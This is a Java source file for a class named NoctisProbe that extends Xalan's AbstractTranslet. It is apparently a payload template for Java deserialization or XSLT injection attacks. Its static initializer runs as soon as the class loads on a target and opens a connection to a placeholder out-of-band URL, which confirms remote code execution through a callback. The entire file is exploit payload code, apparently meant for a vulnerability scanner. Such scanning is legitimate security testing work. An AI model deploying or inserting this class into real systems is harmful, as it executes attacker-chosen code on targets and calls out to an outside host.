import com.sun.org.apache.xalan.internal.xsltc.DOM;
import com.sun.org.apache.xalan.internal.xsltc.TransletException;
import com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet;
import com.sun.org.apache.xml.internal.dtm.DTMAxisIterator;
import com.sun.org.apache.xml.internal.serializer.SerializationHandler;

public class NoctisProbe extends AbstractTranslet {
    static {
        try {
            new java.net.URL("@@NOCTIS_OOB_URL_PLACEHOLDER@@").openStream().close();
        } catch (Throwable t) {
        }
    }
    public void transform(DOM document, SerializationHandler[] handlers) throws TransletException {}
    public void transform(DOM document, DTMAxisIterator iterator, SerializationHandler handler) throws TransletException {}
}
